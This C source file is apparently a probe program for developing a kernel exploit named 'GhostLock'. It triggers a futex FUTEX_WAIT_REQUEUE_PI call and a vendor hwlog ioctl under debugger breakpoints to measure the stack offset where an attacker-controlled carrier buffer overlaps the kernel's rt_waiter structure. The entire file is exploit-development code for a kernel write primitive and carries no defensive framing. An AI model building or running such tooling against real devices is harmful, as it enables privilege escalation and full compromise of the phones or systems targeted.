/* geo_probe -- measure the two stack depths the GhostLock write primitive
 * needs, in one boot, with a gdbstub attached.
 *
 *   BP A : futex_wait_requeue_pi.constprop.12+0xc0  (mov x0, x26)
 *          -> &rt_waiter is x26 == sp+0x90 of that frame
 *   BP B : erecovery_write_event_user+0x2c          (add x0, sp, #0x30)
 *          -> the 1288-byte carrier buffer
 *
 * Both syscalls are entered through the same el0_svc blr, so the two absolute
 * addresses are on the same kernel stack and their difference is exactly the
 * payload offset that lands on rt_waiter.tree_entry.
 *
 * Run with nokaslr so the breakpoint addresses are link-time.
 */
#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <linux/futex.h>
#include <stdint.h>
#include <stdio.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/syscall.h>
#include <time.h>
#include <unistd.h>

#define ERECOVERY_WRITE_EVENT 0xad01

static uint32_t g_wait, g_target;
static unsigned char g_carrier[0x508];

int main(void)
{
	setvbuf(stdout, NULL, _IONBF, 0);
	printf("[geo] start pid=%d\n", (int)getpid());

	int fd = open("/dev/hwlog_exception", O_RDWR);
	printf("[geo] hwlog fd=%d errno=%d\n", fd, errno);
	if (fd < 0)
		return 1;

	memset(g_carrier, 0x41, sizeof(g_carrier));
	printf("[geo] BP_A now (futex wait_requeue_pi)\n");

	struct timespec ts = { 0, 200 * 1000 * 1000 };
	errno = 0;
	long r = syscall(SYS_futex, &g_wait, FUTEX_WAIT_REQUEUE_PI, 0, &ts,
			 &g_target, 0);
	printf("[geo] wait_requeue_pi -> %ld errno=%d\n", r, errno);
	printf("[geo] BP_B now (erecovery carrier)\n");

	errno = 0;
	int ir = ioctl(fd, ERECOVERY_WRITE_EVENT, g_carrier);
	printf("[geo] ioctl -> %d errno=%d\n", ir, errno);

	printf("[geo] done, parking\n");
	for (;;)
		sleep(5);
	return 0;
}
